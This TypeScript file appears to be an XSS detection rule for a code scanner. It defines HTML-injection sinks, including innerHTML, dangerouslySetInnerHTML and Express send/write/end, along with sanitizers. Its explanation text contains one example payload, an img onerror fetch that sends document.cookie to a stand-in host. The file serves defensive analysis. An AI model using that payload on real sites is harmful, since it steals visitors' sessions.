import ts from "typescript";
import { unwrap } from "../project/origin.ts";
import type { Rule, SinkContext, SinkSpec } from "./types.ts";

const base = { cwe: 79, severity: "high" } as const;
const REQUEST_OBJECT = /^\w+\.(?:body|query|params|headers|cookies)$/;
const HTML_TYPE = /html/i;

const CONTENT_TYPE = /^content-type$/i;

/** The content type a call such as `res.type(x)` or `res.set("Content-Type", x)` declares. */
function declaredType(call: ts.CallExpression): string | undefined {
  if (!ts.isPropertyAccessExpression(call.expression)) return undefined;
  const method = call.expression.name.text;
  const [first, second] = call.arguments;
  const written = (node: ts.Node | undefined) =>
    node && ts.isStringLiteralLike(node) ? node.text : undefined;
  if (method === "type" || method === "contentType") return written(first);
  if (!/^(?:set|header|setHeader|writeHead)$/.test(method)) return undefined;
  if (written(first) !== undefined) return CONTENT_TYPE.test(written(first)!) ? written(second) : undefined;
  const headers = call.arguments.find(ts.isObjectLiteralExpression);
  const header = headers?.properties.find(
    (property): property is ts.PropertyAssignment =>
      ts.isPropertyAssignment(property) &&
      (ts.isStringLiteralLike(property.name) || ts.isIdentifier(property.name)) &&
      CONTENT_TYPE.test(property.name.text),
  );
  return written(header?.initializer);
}

/** An HTML type that some call inside `node` declares on `receiver`. */
function htmlTypeWithin(node: ts.Node, receiver: string): string | undefined {
  if (ts.isCallExpression(node) && ts.isPropertyAccessExpression(node.expression)) {
    const type = declaredType(node);
    const target = node.expression.expression.getText().split(".")[0];
    if (type !== undefined && target === receiver && HTML_TYPE.test(type)) return type;
  }
  return ts.forEachChild(node, (child) => htmlTypeWithin(child, receiver));
}

/** The content type in force at `node`: from its own chain, or from a statement that always runs first. */
function contentType(node: ts.Node): string | undefined {
  // res.type("text/plain").send(...)
  let receiver: ts.Node = node;
  while (ts.isCallExpression(receiver) && ts.isPropertyAccessExpression(receiver.expression)) {
    receiver = receiver.expression.expression;
    if (ts.isCallExpression(receiver)) {
      const type = declaredType(receiver);
      if (type !== undefined) return type;
    }
  }
  if (!ts.isIdentifier(receiver)) return undefined;
  for (let current: ts.Node = node; current.parent; current = current.parent) {
    const parent = current.parent;
    if (ts.isFunctionLike(parent)) break;
    if (!ts.isBlock(parent) && !ts.isSourceFile(parent)) continue;
    const earlier = parent.statements.slice(0, parent.statements.indexOf(current as ts.Statement));
    for (const statement of earlier.reverse()) {
      if (!ts.isExpressionStatement(statement)) {
        // inside a branch or a loop it may or may not run, so only an HTML type counts
        const html = htmlTypeWithin(statement, receiver.text);
        if (html !== undefined) return html;
        continue;
      }
      for (
        let call: ts.Node = statement.expression;
        ts.isCallExpression(call) && ts.isPropertyAccessExpression(call.expression);
        call = call.expression.expression
      ) {
        const target = call.expression.expression;
        const type = declaredType(call);
        if (type !== undefined && target.getText().split(".")[0] === receiver.text) return type;
      }
    }
  }
  return undefined;
}

/** A string that the browser will read as a page: not an object, and not declared as something else. */
const sendsHtml = ({ node, value, origins }: SinkContext) => {
  const sent = unwrap(value);
  if (ts.isObjectLiteralExpression(sent) || ts.isArrayLiteralExpression(sent)) return false;
  if (REQUEST_OBJECT.test(sent.getText())) return false;
  const resolved = origins.resolveValue(sent);
  if (
    resolved?.kind === "node" &&
    (ts.isObjectLiteralExpression(resolved.node) || ts.isArrayLiteralExpression(resolved.node))
  )
    return false;
  const type = contentType(node);
  return type === undefined || HTML_TYPE.test(type);
};

/** `write` and `end` set no content type of their own, and a browser does not sniff JSON into a page. */
const writesHtml = (context: SinkContext) => {
  const sent = unwrap(context.value);
  if (ts.isCallExpression(sent) && context.origins.originOf(sent.expression) === "global:JSON.stringify")
    return false;
  return sendsHtml(context);
};

const sinks: SinkSpec[] = [
  { ...base, kind: "property-write", property: "innerHTML" },
  { ...base, kind: "property-write", property: "outerHTML" },
  { ...base, kind: "call", callee: "*.insertAdjacentHTML", args: [1] },
  { ...base, kind: "call", callee: "global:document.write", args: [0] },
  { ...base, kind: "call", callee: "global:document.writeln", args: [0] },
  { ...base, kind: "jsx-attribute", attribute: "dangerouslySetInnerHTML" },
  ...["Html", "Script", "Style", "Url", "ResourceUrl"].map(
    (kind): SinkSpec => ({ ...base, kind: "call", callee: `*.bypassSecurityTrust${kind}`, args: [0] }),
  ),
  { ...base, kind: "call", callee: "express:response.send", args: [0], when: sendsHtml },
  { ...base, kind: "call", callee: "express:response.write", args: [0], when: writesHtml },
  { ...base, kind: "call", callee: "express:response.end", args: [0], when: writesHtml },
];

export const xss: Rule = {
  id: "xss",
  title: "Cross-Site Scripting (XSS)",
  owasp: "A05:2025 Injection",
  detect: {
    kind: "taint",
    sinks,
    sanitizers: [
      "dompurify:sanitize",
      "isomorphic-dompurify:sanitize",
      "escape-html:default",
      "he:encode",
      "lodash:escape",
      "validator:escape",
    ],
  },
  explain: {
    why: "Input is placed into the page as markup, so a browser runs any script inside it with the victim's session.",
    attack:
      "A link carrying <img src=x onerror=fetch('//evil.example/?c='+document.cookie)> steals the cookies of whoever opens it.",
    fix: "Insert text as text (textContent, or normal framework binding). When HTML is required, clean it with DOMPurify or escape it for the server response.",
    secureExample: "element.textContent = name;",
  },
};
